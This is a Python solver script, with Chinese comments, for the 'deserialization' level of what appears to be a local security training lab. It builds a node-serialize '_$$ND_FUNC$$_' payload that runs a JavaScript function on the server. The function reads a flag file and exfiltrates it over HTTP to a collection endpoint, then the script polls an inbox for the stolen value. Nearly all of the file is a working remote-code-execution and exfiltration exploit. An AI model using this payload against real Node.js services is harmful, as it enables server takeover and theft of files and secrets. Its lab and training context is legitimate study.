#!/usr/bin/env python3
"""09 · 反序列化 RCE 自动化：发送 _$$ND_FUNC$$_ 载荷并轮询外带收件箱。

对应关卡：deserialization
用法：python scripts/python/09_deser_rce.py [--base-url http://127.0.0.1:8401]
      [--internal-base http://127.0.0.1:8401]
"""
from __future__ import annotations

import json
import os
import time
from urllib.parse import unquote

from common import build_parser, new_session, normalize_base, require_flag

DEFAULT_INTERNAL = os.environ.get("BREACHLAB_INTERNAL_TARGET", "http://127.0.0.1:8401")


def build_payload(exfil_base: str) -> str:
    code = (
        "function(){"
        "const fs=require('fs');"
        "const v=fs.readFileSync('labs/target/lab-secret/deser-flag.txt','utf8');"
        f"require('http').get('{exfil_base}/api/deser/exfil?d='+encodeURIComponent(v));"
        "return {ok:true};"
        "}()"
    )
    return "_$$ND_FUNC$$_" + code


def main() -> None:
    parser = build_parser("BreachLab · 反序列化 RCE")
    parser.add_argument("--internal-base", default=DEFAULT_INTERNAL, help="Payload 中回连时使用的容器内部靶场地址")
    parser.add_argument("--wait", type=float, default=8.0, help="等待外带结果的最长秒数")
    args = parser.parse_args()
    base = normalize_base(args.base_url)
    internal = normalize_base(args.internal_base)
    session = new_session(args)

    payload = build_payload(internal)
    response = session.post(
        f"{base}/api/deser/import",
        json={"profile": payload},
        timeout=args.timeout,
    )
    if not response.ok:
        raise SystemExit(f"[-] 反序列化请求失败：HTTP {response.status_code} {response.text[:200]}")
    print("[*] 已发送反序列化载荷，开始轮询 /api/deser/inbox …")

    deadline = time.monotonic() + args.wait
    while time.monotonic() < deadline:
        inbox = session.get(f"{base}/api/deser/inbox", timeout=args.timeout)
        if inbox.ok:
            items = inbox.json().get("items", [])
            for item in items:
                decoded = unquote(str(item.get("data", "")))
                if "FLAG{" in decoded:
                    require_flag("deserialization", decoded)
                    return
        time.sleep(0.25)
    raise SystemExit("[-] 等待超时：外带收件箱中没有 FLAG（检查 internal-base 是否可达）")


if __name__ == "__main__":
    main()
